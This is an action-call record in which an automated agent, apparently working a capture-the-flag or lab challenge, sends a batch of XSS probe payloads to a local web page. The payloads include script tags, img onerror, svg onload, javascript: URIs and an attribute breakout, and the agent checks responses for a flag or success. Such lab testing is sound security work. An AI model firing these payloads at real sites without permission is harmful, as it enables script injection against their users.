# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect all 200 OK with payload reflection in value attribute; look for responses WITHOUT TypeError message as success signal","directly_call_identifier":"xss_keyword_filter_probe","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32782","concurrent":5,"https":"auto","max-body-size":4096,"method":"GET","paths":"|TOOL_PARAM_paths_v29jkk|\n/page?name=%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E\n/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert%28%27XSS%27%29%3E\n/page?name=%3Csvg%20onload%3Dalert%28%27XSS%27%29%3E\n/page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E\n/page?name=javascript%3Aalert%28%27XSS%27%29\n/page?name=%3Ca%20href%3D%27javascript%3Aalert%28%22XSS%22%29%27%3EXSS%3C%2Fa%3E\n/page?name=%3Ciframe%20src%3Djavascript%3Aalert%28%27XSS%27%29%3E\n/page?name=%22-alert%281%29-%22\n|TOOL_PARAM_paths_END_v29jkk|","redirect-times":0,"regexp-match":"TypeError|flag|success|XSS","timeout":10}}
```

